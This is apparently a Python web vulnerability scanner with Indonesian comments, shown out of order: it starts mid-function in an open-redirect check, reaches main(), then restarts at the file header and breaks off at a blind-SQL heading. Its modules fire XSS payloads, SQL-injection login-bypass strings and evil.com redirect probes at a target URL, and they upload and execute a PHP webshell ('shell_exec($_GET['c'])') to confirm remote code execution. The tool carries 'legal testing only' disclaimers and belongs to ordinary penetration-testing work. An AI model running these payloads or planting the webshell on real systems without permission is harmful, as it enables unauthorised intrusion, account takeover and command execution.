        tested.add(param)

        # Baseline: request tanpa payload redirect
        base_r = get(inject_param(target_url, param, "http://normalsite.com"), follow=False)
        base_status = base_r.status_code if base_r else 200
        base_loc    = (base_r.headers.get("Location", "") if base_r else "").lower()

        for payload in REDIRECT_PAYLOADS:
            r = get(inject_param(target_url, param, payload), follow=False)
            if r and r.status_code in (301, 302, 303, 307, 308):
                loc = r.headers.get("Location", "")
                loc_domain = urllib.parse.urlparse(loc).netloc.lower()
                # Pastikan redirect ke evil.com, bukan redirect yang sama dengan baseline
                if "evil.com" in loc_domain and loc.lower() != base_loc:
                    detail = f"Open Redirect | param='{param}' | redirect ke: {loc}"
                    add_vuln("Redirect", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Open HTTP Redirect")

# ═══════════════════════════════════════════════════════
#  MODUL 9 — WEAK SESSION IDs
# ═══════════════════════════════════════════════════════

def scan_session(target_url: str):
    section("Weak Session IDs")
    found_any = False
    sessions_collected = []

    print(f"  {INFO} Mengambil 5 session ID baru (request terpisah)...")
    for _ in range(5):
        s = requests.Session()
        s.headers.update(SESSION.headers)
        try:
            r = s.get(target_url, timeout=TIMEOUT, verify=False)
            for cookie in r.cookies:
                if any(k in cookie.name.lower() for k in
                       ("sess", "session", "sid", "phpsessid", "jsessionid", "asp.net_sessionid")):
                    sessions_collected.append({
                        "name":     cookie.name,
                        "value":    cookie.value,
                        "secure":   cookie.secure,
                        "httponly": bool(cookie.has_nonstandard_attr("HttpOnly")),
                        "samesite": cookie.get_nonstandard_attr("SameSite", "None"),
                    })
        except Exception:
            pass

    if not sessions_collected:
        result_row(INFO, "Tidak ada session cookie ditemukan di halaman ini")
        return

    print(f"  {INFO} Ditemukan {len(sessions_collected)} session cookie — menganalisis...")
    seen: set = set()
    for sc in sessions_collected:
        name, val = sc["name"], sc["value"]
        issues = []
        if len(val) < 16:
            issues.append(f"terlalu pendek ({len(val)} karakter, mudah di-brute force)")
        if val.isdigit():
            issues.append("hanya angka (tidak acak)")
        if re.fullmatch(r"[0-9a-f]+", val.lower()) and len(val) < 24:
            issues.append("hex terlalu pendek (entropi rendah)")
        if not sc["secure"]:
            issues.append("flag Secure tidak ada (cookie bisa dicuri via HTTP)")
        if not sc["httponly"]:
            issues.append("flag HttpOnly tidak ada (rentan XSS cookie theft)")
        if sc["samesite"].lower() in ("none", ""):
            issues.append("SameSite tidak di-set (rentan CSRF)")

        if name not in seen:
            if issues:
                detail = f"Weak Session | {name}={val[:16]}... | {', '.join(issues)}"
                add_vuln("WeakSession", detail)
                result_row(VULN, detail)
                found_any = True
            else:
                result_row(SAFE, f"Cookie '{name}' — atribut keamanan memadai")
            seen.add(name)

    # Cek sequential
    name0 = sessions_collected[0]["name"]
    vals = [sc["value"] for sc in sessions_collected if sc["name"] == name0]
    if len(vals) >= 3:
        try:
            def to_int(v: str) -> int:
                return int(v, 16) if re.fullmatch(r"[0-9a-f]+", v.lower()) else int(v)
            ints = [to_int(v) for v in vals[:3]]
            diffs = [ints[i+1] - ints[i] for i in range(len(ints)-1)]
            if len(set(diffs)) == 1 and diffs[0] != 0:
                detail = f"Session ID SEQUENTIAL! Selisih tetap={diffs[0]} — sangat mudah diprediksi"
                add_vuln("WeakSession", detail)
                result_row(VULN, detail)
                found_any = True
        except Exception:
            pass

    if not found_any:
        result_row(SAFE, "Session ID terlihat aman")

# ═══════════════════════════════════════════════════════
#  MODUL 10 — CSP BYPASS ANALYSIS
# ═══════════════════════════════════════════════════════

def scan_csp(target_url: str):
    section("CSP — Content Security Policy Analysis")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    csp = resp.headers.get("Content-Security-Policy", "")
    if not csp:
        detail = "Tidak ada header CSP — semua skrip dari semua sumber diizinkan!"
        add_vuln("CSP", detail)
        result_row(VULN, detail)
        found_any = True
    else:
        result_row(INFO, f"CSP ditemukan: {csp[:90]}{'...' if len(csp) > 90 else ''}")
        checks = [
            ("unsafe-inline" in csp,
             "'unsafe-inline' di-set — inline script/style diizinkan"),
            ("unsafe-eval" in csp,
             "'unsafe-eval' di-set — eval() diizinkan"),
            (bool(re.search(r"script-src[^;]*\*", csp)),
             "script-src pakai wildcard '*' — semua domain diizinkan"),
            ("data:" in csp,
             "'data:' URI diizinkan — bisa load skrip via data URI"),
            (not re.search(r"default-src|script-src", csp),
             "Tidak ada default-src / script-src — CSP tidak lengkap"),
            ("http://" in csp,
             "Sumber HTTP (bukan HTTPS) diizinkan — rentan MITM injection"),
        ]
        for is_vuln, msg in checks:
            if is_vuln:
                add_vuln("CSP", msg)
                result_row(VULN, msg)
                found_any = True
            else:
                result_row(SAFE, f"CSP OK: tidak ada '{msg.split(' ')[0]}'")

    # Security headers tambahan
    extra = {
        "X-Frame-Options":           "anti-Clickjacking",
        "X-Content-Type-Options":    "anti-MIME sniffing",
        "Strict-Transport-Security": "HSTS",
        "Referrer-Policy":           "Referrer leakage protection",
        "Permissions-Policy":        "Feature Policy",
    }
    missing = [f"{h} ({d})" for h, d in extra.items() if h not in resp.headers]
    if missing:
        result_row(WARN, f"Header keamanan tidak ada: {', '.join(missing)}")
    else:
        result_row(SAFE, "Semua security header tambahan hadir")

    if not found_any:
        result_row(SAFE, "CSP terlihat cukup ketat")

# ═══════════════════════════════════════════════════════
#  MODUL 11 — FILE UPLOAD VULNERABILITY
# ═══════════════════════════════════════════════════════

UPLOAD_WEBSHELL_PHP  = b"<?php echo 'VULSCAN_RCE:'.shell_exec($_GET['c']); ?>"
UPLOAD_WEBSHELL_NAME = "test_upload.php"

def scan_upload(target_url: str):
    section("File Upload Vulnerability")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    soup = BeautifulSoup(resp.text, "html.parser")
    upload_forms = []
    for form in soup.find_all("form"):
        if not form.find("input", {"type": "file"}):
            continue
        action = form.get("action", "")
        p = urllib.parse.urlparse(target_url)
        if action.startswith("http"):
            furl = action
        elif action.startswith("/"):
            furl = f"{p.scheme}://{p.netloc}{action}"
        elif action in ("", "#"):
            furl = target_url
        else:
            furl = target_url.rstrip("/") + "/" + action
        upload_forms.append({"url": furl, "form": form})

    if not upload_forms:
        result_row(INFO, "Tidak ada form upload file di halaman ini"); return

    print(f"  {INFO} Ditemukan {len(upload_forms)} form upload — mencoba upload PHP webshell...")
    blocked_re = re.compile(
        r"not allowed|tidak diizinkan|invalid file|file type|only image|"
        r"extension not|rejected|hanya|only|gagal|failed",
        re.IGNORECASE,
    )
    for i, uf in enumerate(upload_forms):
        form_el = uf["form"]
        file_input = form_el.find("input", {"type": "file"})
        file_field = file_input.get("name", "file")

        other_data = {}
        for inp in form_el.find_all("input"):
            t = inp.get("type", "text").lower()
            n = inp.get("name", "")
            if not n or t in ("file", "submit", "button", "reset", "image"):
                continue
            other_data[n] = inp.get("value", "") or ("1" if t == "hidden" else "test")

        try:
            files = {file_field: (UPLOAD_WEBSHELL_NAME, UPLOAD_WEBSHELL_PHP, "application/x-php")}
            r = SESSION.post(uf["url"], files=files, data=other_data,
                             timeout=TIMEOUT, verify=False, allow_redirects=True)
        except Exception as e:
            result_row(WARN, f"Upload error form #{i+1}: {e}"); continue

        if blocked_re.search(r.text):
            result_row(SAFE, f"Form #{i+1} — server menolak file PHP (validasi berjalan)")
            continue

        base = urllib.parse.urlparse(target_url)
        base_root = f"{base.scheme}://{base.netloc}"
        paths = ["/uploads/", "/upload/", "/files/", "/images/", "/media/", "/tmp/"]
        rce_confirmed = False
        for path in paths:
            r2 = get(base_root + path + UPLOAD_WEBSHELL_NAME + "?c=id")
            if r2 and "VULSCAN_RCE:" in r2.text:
                detail = f"File Upload RCE! | form #{i+1} | webshell aktif: {base_root+path+UPLOAD_WEBSHELL_NAME}"
                add_vuln("FileUpload", detail)
                result_row(VULN, detail)
                found_any = True
                rce_confirmed = True
                break
        if not rce_confirmed:
            if r.status_code == 200 and not blocked_re.search(r.text):
                detail = f"File Upload — server tidak menolak PHP | form #{i+1} (path upload tidak diketahui, verifikasi manual)"
                add_vuln("FileUpload", detail)
                result_row(WARN, detail)
                found_any = True

    if not found_any:
        result_row(SAFE, "Tidak ditemukan kerentanan File Upload")

# ═══════════════════════════════════════════════════════
#  LAPORAN AKHIR
# ═══════════════════════════════════════════════════════

def print_final_report(target_url: str, modules_run: list):
    total = sum(len(v) for v in RESULTS.values())
    sep = "═" * 56

    print(f"\n{C}{B}{sep}")
    print(f"  LAPORAN AKHIR — VulScan")
    print(f"{sep}{RS}")
    print(f"  URL    : {target_url}")
    print(f"  Modul  : {', '.join(modules_run)}")
    print(f"  Total  : {R}{B}{total} vulnerability terkonfirmasi{RS}")
    print(f"{C}{sep}{RS}")

    if RESULTS:
        for module, items in RESULTS.items():
            print(f"\n  {R}{B}[{module}] — {len(items)} temuan:{RS}")
            for item in items:
                for line in item.split("\n"):
                    print(f"    {R}-> {line}{RS}")
    else:
        print(f"\n  {G}Tidak ada vulnerability terkonfirmasi.{RS}")
        print(f"  {G}(Semua modul sudah dibandingkan dengan baseline response){RS}")

    print(f"\n  {Y}Prinsip deteksi: setiap temuan dibandingkan vs baseline.{RS}")
    print(f"  {Y}Response sama = tidak dilaporkan. Hanya perbedaan nyata = VULN.{RS}")
    print(f"\n  {Y}Gunakan VulScan HANYA pada sistem yang Anda miliki / izinkan.{RS}")
    print(f"{C}{'═'*56}{RS}\n")

# ═══════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        prog="vulscan",
        description="VulScan — Web Vulnerability Scanner dengan baseline comparison",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog="""Contoh:
  python vulscan.py -url http://target.com/login.php -all
  python vulscan.py -url http://target.com/page?id=1 -xss -sql -cmdi
  python vulscan.py -url http://target.com/search?q=1 -xss -sqliblind -lfi
        """
    )
    parser.add_argument("-url",       required=True, metavar="URL", help="URL target")
    parser.add_argument("-all",       action="store_true", help="Jalankan semua modul")
    parser.add_argument("-xss",       action="store_true", help="XSS (Reflected + DOM + Stored)")
    parser.add_argument("-sql",       action="store_true", help="SQL Injection + Admin Bypass")
    parser.add_argument("-sqliblind", action="store_true", help="SQL Injection Blind (time-based)")
    parser.add_argument("-cmdi",      action="store_true", help="Command Injection")
    parser.add_argument("-lfi",       action="store_true", help="Local File Inclusion")
    parser.add_argument("-csrf",      action="store_true", help="CSRF Detection")
    parser.add_argument("-brute",     action="store_true", help="Brute Force Login")
    parser.add_argument("-redirect",  action="store_true", help="Open HTTP Redirect")
    parser.add_argument("-session",   action="store_true", help="Weak Session IDs")
    parser.add_argument("-csp",       action="store_true", help="CSP Header Analysis")
    parser.add_argument("-upload",    action="store_true", help="File Upload Vulnerability")

    args = parser.parse_args()

    flags = ["xss", "sql", "sqliblind", "cmdi", "lfi", "csrf",
             "brute", "redirect", "session", "csp", "upload"]
    active = [f for f in flags if getattr(args, f)]
    if not active and not args.all:
        parser.error("Pilih minimal satu modul, atau gunakan -all untuk semua")
    if args.all:
        active = flags

    banner()

    url = args.url.strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
        print(f"  {WARN} Protocol tidak ada, menggunakan: {url}")

    print(f"\n  {B}Target : {url}{RS}")
    print(f"  {B}Modul  : {', '.join(active)}{RS}")
    print(f"  {C}Prinsip: setiap injeksi dibandingkan dengan baseline response{RS}")

    module_map = {
        "xss":       scan_xss,
        "sql":       scan_sqli,
        "sqliblind": scan_sqliblind,
        "cmdi":      scan_cmdi,
        "lfi":       scan_lfi,
        "csrf":      scan_csrf,
        "brute":     scan_brute,
        "redirect":  scan_redirect,
        "session":   scan_session,
        "csp":       scan_csp,
        "upload":    scan_upload,
    }

    for mod in active:
        module_map[mod](url)

    print_final_report(url, active)


if __name__ == "__main__":
    main()
#!/usr/bin/env python3
"""
 __   __   _   _  _     ____   ____    _    _   _
 \ \ / /  | | | || |   / ___| / ___|  / \  | \ | |
  \ V /   | | | || |   \___ \| |     / _ \ |  \| |
   | |    | |_| || |___ ___) | |___ / ___ \| |\  |
   |_|     \___/ |_____|____/ \____/_/   \_|_| \_|

  Web Vulnerability Scanner v2.0 — by VulScan
  Untuk keperluan edukasi & pengujian legal saja.

Penggunaan:
  python vulscan.py -url <URL> -all
  python vulscan.py -url <URL> -xss -sql -cmdi
  python vulscan.py -url <URL> -brute -lfi -csrf

Modul tersedia:
  -all        Jalankan semua modul
  -xss        XSS Reflected + DOM + Stored
  -sql        SQL Injection (error-based + admin bypass)
  -sqliblind  SQL Injection Blind (time-based)
  -cmdi       Command Injection
  -lfi        Local File Inclusion
  -csrf       CSRF Detection
  -brute      Brute Force Login
  -redirect   Open HTTP Redirect
  -session    Weak Session IDs
  -csp        CSP Header Analysis
  -upload     File Upload Vulnerability
"""

import argparse
import sys
import re
import time
import uuid
import urllib.parse
from typing import Optional

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Missing dependencies. Install:")
    print("    pip install requests beautifulsoup4")
    sys.exit(1)

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ═══════════════════════════════════════════════════════
#  WARNA & TAMPILAN
# ═══════════════════════════════════════════════════════

R  = "\033[91m"
G  = "\033[92m"
Y  = "\033[93m"
C  = "\033[96m"
W  = "\033[97m"
B  = "\033[1m"
RS = "\033[0m"

VULN = f"{R}{B}[VULN]{RS}"
SAFE = f"{G}[SAFE]{RS}"
INFO = f"{C}[INFO]{RS}"
WARN = f"{Y}[WARN]{RS}"
TRY  = f"{Y}[...]{RS}"

def banner():
    print(f"""
{C}{B}
 __   __   _   _  _     ____   ____    _    _   _
 \ \ / /  | | | || |   / ___| / ___|  / \\  | \\ | |
  \\ V /   | | | || |   \\___ \\| |     / _ \\ |  \\| |
   | |    | |_| || |___ ___) | |___ / ___ \\| |\\  |
   |_|     \\___/ |_____|____/ \\____/_/   \\_|_| \\_|
{RS}
  {W}{B}Web Vulnerability Scanner v2.0{RS}
  {Y}Prinsip: Selalu bandingkan baseline — tidak ada false positive{RS}
  {Y}Hanya untuk sistem yang Anda miliki / izinkan{RS}
  {'─'*54}""")

def section(title: str):
    pad = max(0, 52 - len(title))
    print(f"\n{C}{B}┌{'─'*54}┐")
    print(f"│  {title}{' '*pad}│")
    print(f"└{'─'*54}┘{RS}")

def result_row(status: str, detail: str):
    print(f"  {status} {detail}")

# ═══════════════════════════════════════════════════════
#  HTTP HELPERS
# ═══════════════════════════════════════════════════════

SESSION = requests.Session()
SESSION.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                  "AppleWebKit/537.36 (KHTML, like Gecko) "
                  "Chrome/120.0.0.0 Safari/537.36"
})
TIMEOUT = 10

def get(url: str, **kw) -> Optional[requests.Response]:
    try:
        return SESSION.get(url, timeout=TIMEOUT, verify=False,
                           allow_redirects=kw.get("follow", True))
    except Exception:
        return None

def post(url: str, data: dict, **kw) -> Optional[requests.Response]:
    try:
        return SESSION.post(url, data=data, timeout=TIMEOUT, verify=False,
                            allow_redirects=kw.get("follow", True))
    except Exception:
        return None

def get_timed(url: str) -> tuple:
    try:
        t = time.time()
        r = SESSION.get(url, timeout=20, verify=False, allow_redirects=True)
        return r, time.time() - t
    except Exception:
        return None, 0.0

def post_timed(url: str, data: dict) -> tuple:
    try:
        t = time.time()
        r = SESSION.post(url, data=data, timeout=20, verify=False, allow_redirects=True)
        return r, time.time() - t
    except Exception:
        return None, 0.0

def extract_forms(html_text: str, base_url: str) -> list:
    soup = BeautifulSoup(html_text, "html.parser")
    forms = []
    for form in soup.find_all("form"):
        action = form.get("action", "")
        method = form.get("method", "get").lower()
        inputs = []
        for inp in form.find_all(["input", "textarea", "select"]):
            inputs.append({
                "type":  inp.get("type", "text").lower(),
                "name":  inp.get("name", ""),
                "value": inp.get("value", ""),
            })
        inputs = [i for i in inputs if i["name"]]
        p = urllib.parse.urlparse(base_url)
        if action.startswith("http"):
            form_url = action
        elif action.startswith("/"):
            form_url = f"{p.scheme}://{p.netloc}{action}"
        elif action in ("", "#"):
            form_url = base_url
        else:
            form_url = base_url.rstrip("/") + "/" + action
        forms.append({"url": form_url, "method": method, "inputs": inputs})
    return forms

def inject_param(base_url: str, param: str, value: str) -> str:
    p = urllib.parse.urlparse(base_url)
    qs = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    qs[param] = [value]
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(qs, doseq=True)))

def fill_form(form: dict, payload: str) -> dict:
    data = {}
    for i in form["inputs"]:
        t, n = i["type"], i["name"]
        if t in ("submit", "button", "reset", "image"):
            continue
        if t in ("text", "search", "email", "url", "textarea", "number", ""):
            data[n] = payload
        elif t == "hidden":
            data[n] = i["value"] or "1"
        else:
            data[n] = i["value"] or "test"
    return data

def fill_form_normal(form: dict) -> dict:
    """Isi form dengan nilai normal untuk mendapat baseline."""
    data = {}
    for i in form["inputs"]:
        t, n = i["type"], i["name"]
        if t in ("submit", "button", "reset", "image"):
            continue
        if t in ("text", "search", "email", "url", "textarea", "number", ""):
            data[n] = "test"
        elif t == "hidden":
            data[n] = i["value"] or "1"
        else:
            data[n] = i["value"] or "test"
    return data

def send_form(form: dict, data: dict, follow: bool = True) -> Optional[requests.Response]:
    if form["method"] == "post":
        return post(form["url"], data, follow=follow)
    qs = urllib.parse.urlencode(data)
    sep = "&" if "?" in form["url"] else "?"
    return get(form["url"] + sep + qs, follow=follow)

# ═══════════════════════════════════════════════════════
#  BASELINE COMPARISON HELPERS
#  Prinsip utama: indikator harus ada di response injected
#  DAN tidak ada di baseline → baru VULN nyata
# ═══════════════════════════════════════════════════════

def indicator_new_in_response(pattern: re.Pattern, baseline: str, injected: str) -> bool:
    """
    Kembalikan True hanya jika:
    - Pola ditemukan di response yang sudah di-inject
    - Pola TIDAK ada di baseline (artinya payload yang menyebabkannya)
    """
    if not pattern.search(injected):
        return False
    if pattern.search(baseline):
        return False  # Sudah ada sebelum inject → bukan dari payload
    return True

def content_changed(baseline: str, injected: str, min_diff: int = 30) -> bool:
    """Cek apakah isi response berubah signifikan."""
    return abs(len(injected) - len(baseline)) >= min_diff

# ═══════════════════════════════════════════════════════
#  SHARED RESULTS
# ═══════════════════════════════════════════════════════

RESULTS: dict = {}

def add_vuln(module: str, detail: str):
    RESULTS.setdefault(module, []).append(detail)

# ═══════════════════════════════════════════════════════
#  MODUL 1 — XSS (Reflected + DOM + Stored)
# ═══════════════════════════════════════════════════════

XSS_PROBES = [
    {
        "payload": "<script>alert('XSS')</script>",
        "check": lambda s: any(
            t.string and "alert" in t.string for t in s.find_all("script")
        ),
    },
    {
        "payload": "<img src=x onerror=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onerror") or "") for t in s.find_all("img")
        ),
    },
    {
        "payload": "<svg onload=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onload") or "") for t in s.find_all("svg")
        ),
    },
    {
        "payload": "<details open ontoggle=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("ontoggle") or "") for t in s.find_all("details")
        ),
    },
    {
        "payload": "<input autofocus onfocus=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onfocus") or "") for t in s.find_all("input")
        ),
    },
    {
        "payload": "<iframe src=javascript:alert('XSS')>",
        "check": lambda s: any(
            "javascript:alert" in (t.get("src") or "") for t in s.find_all("iframe")
        ),
    },
    {
        "payload": "<video><source onerror=alert('XSS')></video>",
        "check": lambda s: any(
            "alert" in (t.get("onerror") or "") for t in s.find_all("source")
        ),
    },
    {
        "payload": "<marquee onstart=alert('XSS')>x</marquee>",
        "check": lambda s: any(
            "alert" in (t.get("onstart") or "") for t in s.find_all("marquee")
        ),
    },
    {
        "payload": "<body onload=alert('XSS')>",
        "check": lambda s: bool(
            s.body and "alert" in (s.body.get("onload") or "")
        ),
    },
    {
        "payload": "<math><mtext></table></math><script>alert('XSS')</script>",
        "check": lambda s: any(
            t.string and "alert" in t.string for t in s.find_all("script")
        ),
    },
]

DOM_XSS_SINKS = [
    r"document\.write\s*\(",
    r"innerHTML\s*=",
    r"outerHTML\s*=",
    r"eval\s*\(",
    r"setTimeout\s*\(",
    r"setInterval\s*\(",
    r"location\.href\s*=",
    r"document\.location\s*=",
]

DOM_XSS_SOURCES = [
    r"location\.hash",
    r"location\.search",
    r"location\.href",
    r"document\.URL",
    r"document\.referrer",
]

def _xss_executable(injected: str, probe: dict, baseline: str = "") -> bool:
    """
    XSS terkonfirmasi hanya jika:
    1. Payload muncul verbatim di response (tidak di-escape server)
    2. Payload tidak ada di baseline (bukan konten asli halaman)
    3. BeautifulSoup parse elemen executable di DOM
    """
    payload = probe["payload"]
    if payload not in injected:
        return False
    if baseline and payload in baseline:
        return False  # Sudah ada sebelum injeksi → false positive
    try:
        return probe["check"](BeautifulSoup(injected, "html.parser"))
    except Exception:
        return False

def scan_xss(target_url: str):
    section("XSS — Reflected + DOM + Stored")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung ke target")
        return
    baseline_text = baseline_resp.text

    # ── 1. Reflected XSS via URL params ─────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL parameter(s) — Reflected XSS...")
        for param in params:
            vuln_found = False
            for probe in XSS_PROBES:
                r = get(inject_param(target_url, param, probe["payload"]))
                if r and _xss_executable(r.text, probe, baseline_text):
                    detail = f"Reflected XSS | param='{param}' | payload executable: {probe['payload'][:50]}"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Param '{param}' — tidak ada XSS (response sama / payload di-escape)")
    else:
        result_row(INFO, "Tidak ada URL parameter — lanjut ke form scan")

    # ── 2. Reflected XSS via Forms ───────────────────────────────────────────
    forms = extract_forms(baseline_text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Reflected XSS...")
        for idx, form in enumerate(text_forms):
            # Ambil baseline form (submit dengan nilai normal)
            norm_data = fill_form_normal(form)
            form_baseline = send_form(form, norm_data)
            form_base_text = form_baseline.text if form_baseline else ""

            vuln_found = False
            for probe in XSS_PROBES:
                data = fill_form(form, probe["payload"])
                if not data:
                    continue
                r = send_form(form, data)
                if r and _xss_executable(r.text, probe, form_base_text):
                    detail = f"Reflected XSS | form #{idx+1} ({form['url']}) | payload: {probe['payload'][:48]}"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Form #{idx+1} — tidak ada XSS (response sama / payload di-escape)")

    # ── 3. DOM XSS (static analysis source+sink) ────────────────────────────
    print(f"  {INFO} Analisis DOM XSS sources & sinks dalam JavaScript...")
    scripts = BeautifulSoup(baseline_text, "html.parser").find_all("script")
    js_code = " ".join(s.string or "" for s in scripts)
    dom_sources = [s for s in DOM_XSS_SOURCES if re.search(s, js_code)]
    dom_sinks   = [s for s in DOM_XSS_SINKS   if re.search(s, js_code)]
    if dom_sources and dom_sinks:
        detail = f"DOM XSS — source: {dom_sources[0]} langsung ke sink: {dom_sinks[0]}"
        add_vuln("XSS", detail)
        result_row(VULN, detail)
        found_any = True
    elif dom_sources or dom_sinks:
        result_row(WARN, f"DOM XSS parsial — hanya {'source' if dom_sources else 'sink'} terdeteksi, verifikasi manual")
    else:
        result_row(SAFE, "DOM XSS — tidak ada source+sink berbahaya di JavaScript")

    # ── 4. Stored XSS ────────────────────────────────────────────────────────
    if text_forms:
        print(f"  {INFO} Testing Stored XSS — kirim payload unik, reload, cek persistensi...")
        marker = f"VULSCAN{uuid.uuid4().hex[:8]}"
        stored_payload = f"<script>alert('{marker}')</script>"
        probe_stored = {
            "payload": stored_payload,
            "check": lambda s, m=marker: any(
                t.string and m in t.string for t in s.find_all("script")
            ),
        }
        for idx, form in enumerate(text_forms):
            data = fill_form(form, stored_payload)
            if not data:
                continue
            send_form(form, data)
            r2 = get(form["url"])
            if r2 and stored_payload in r2.text:
                try:
                    if probe_stored["check"](BeautifulSoup(r2.text, "html.parser")):
                        detail = f"Stored XSS | form #{idx+1} ({form['url']}) — payload persist & executable di DOM!"
                        add_vuln("XSS", detail)
                        result_row(VULN, detail)
                        found_any = True
                        continue
                except Exception:
                    pass
            result_row(SAFE, f"Form #{idx+1} — Stored XSS tidak terdeteksi (payload tidak persist)")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan XSS (Reflected / DOM / Stored)")

# ═══════════════════════════════════════════════════════
#  MODUL 2 — SQL INJECTION (Error-based + Admin Bypass)
# ═══════════════════════════════════════════════════════

SQL_BYPASS_PAYLOADS = [
    ("' OR '1'='1'--",          "x"),
    ("' OR '1'='1'#",           "x"),
    ("' OR 1=1--",              "x"),
    ("' OR 1=1#",               "x"),
    ("admin'--",                "x"),
    ("admin' #",                "x"),
    ("' OR 'a'='a'--",          "x"),
    ("' OR 'x'='x",             "x"),
    ("1' OR '1'='1'--",         "x"),
    ("' UNION SELECT 1,1--",    "x"),
    ("' UNION SELECT 1,1,1--",  "x"),
    ("admin",                   "' OR '1'='1'--"),
    ("admin",                   "' OR 1=1--"),
    ("admin",                   "' OR 'a'='a"),
    ("\" OR \"1\"=\"1\"--",     "x"),
    ("' OR ''='",               "x"),
    (") OR ('1'='1'--",         "x"),
]

SQL_ERROR_RE = re.compile(
    r"sql syntax|mysql_fetch|mysql_num_rows|ORA-\d+|SQLSTATE|"
    r"Unclosed quotation mark|quoted string not properly terminated|"
    r"PostgreSQL.*ERROR|Warning.*mysql|valid MySQL result|"
    r"mssql_query|SQLite3::query|sqlite_query|pg_query|"
    r"Column count doesn't match|SELECT statements have a different number",
    re.IGNORECASE,
)

SQL_ERROR_PROBES = ["'", "''", "' OR '1'='1", "1 UNION SELECT NULL--"]

def _is_logged_in(r: requests.Response, login_url: str) -> bool:
    soup    = BeautifulSoup(r.text, "html.parser")
    text_lo = r.text.lower()
    url_lo  = r.url.lower()
    orig_lo = login_url.lower().rstrip("/")

    if soup.find("input", {"type": "password"}):
        return False
    if url_lo.rstrip("/") == orig_lo:
        return False
    if any(k in url_lo for k in ("login", "signin", "sign-in", "auth")):
        return False

    signals = [
        bool(soup.find("a", string=re.compile(r"logout|log out|sign out|keluar", re.I))),
        bool(soup.find(attrs={"href": re.compile(r"logout|signout|sign-out", re.I)})),
        any(k in url_lo for k in ("dashboard", "panel", "admin", "welcome", "home", "profile")),
        bool(re.search(r"welcome|selamat datang|logged in|dashboard", text_lo)),
    ]
    return any(signals)

def scan_sqli(target_url: str):
    section("SQL Injection — Error-based & Admin Bypass")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return
    baseline_text = baseline_resp.text

    # ── 1. Error-based via URL params ────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — SQL error-based (dengan baseline)...")
        for param in params:
            # Baseline per-param: inject nilai normal dulu
            param_baseline = get(inject_param(target_url, param, "normal_test_value"))
            param_base_text = param_baseline.text if param_baseline else baseline_text

            vuln_found = False
            for payload in SQL_ERROR_PROBES:
                r = get(inject_param(target_url, param, payload))
                if r and indicator_new_in_response(SQL_ERROR_RE, param_base_text, r.text):
                    detail = f"SQL error-based | param='{param}' | payload: {payload!r}"
                    add_vuln("SQLi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Param '{param}' — tidak ada SQL error baru (response sama dengan baseline)")

    # ── 2. Admin Bypass via Login Form ───────────────────────────────────────
    forms = extract_forms(baseline_text, target_url)
    login_forms = [f for f in forms if any(i["type"] == "password" for i in f["inputs"])]

    if login_forms:
        print(f"  {INFO} Ditemukan {len(login_forms)} login form — mencoba {len(SQL_BYPASS_PAYLOADS)} admin bypass payload...")
        for fi, form in enumerate(login_forms):
            ufs = [i for i in form["inputs"] if i["type"] in ("text", "email", "") and i["name"]]
            pfs = [i for i in form["inputs"] if i["type"] == "password" and i["name"]]
            if not ufs or not pfs:
                continue
            uf = ufs[0]["name"]
            pf = pfs[0]["name"]

            for idx, (u, p) in enumerate(SQL_BYPASS_PAYLOADS, 1):
                print(f"  {TRY} [{idx:02d}/{len(SQL_BYPASS_PAYLOADS)}] user={u[:22]!r:<25} pass={p[:15]!r}", end="\r")
                data = {}
                for inp in form["inputs"]:
                    t, n = inp["type"], inp["name"]
                    if t in ("submit", "button", "reset", "image"):
                        continue
                    if n == uf:
                        data[n] = u
                    elif n == pf:
                        data[n] = p
                    elif t == "hidden":
                        data[n] = inp["value"] or "1"
                    else:
                        data[n] = inp["value"] or "test"
                r = send_form(form, data)
                if r and _is_logged_in(r, form["url"]):
                    detail = (f"Admin BYPASS BERHASIL | form #{fi+1}\n"
                              f"           user={u!r} | pass={p!r}\n"
                              f"           Redirect ke → {r.url}")
                    add_vuln("SQLi", detail)
                    print(f"\n  {VULN} {detail}")
                    found_any = True
                    break
            else:
                print(f"\n  {SAFE} Form #{fi+1} — semua {len(SQL_BYPASS_PAYLOADS)} payload bypass gagal (tidak bisa masuk)")
    else:
        result_row(INFO, "Tidak ada login form di halaman ini")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan SQL Injection / admin bypass")

# ═══════════════════════════════════════════════════════
#  MODUL 3 — SQL INJECTION BLIND (Time-based)
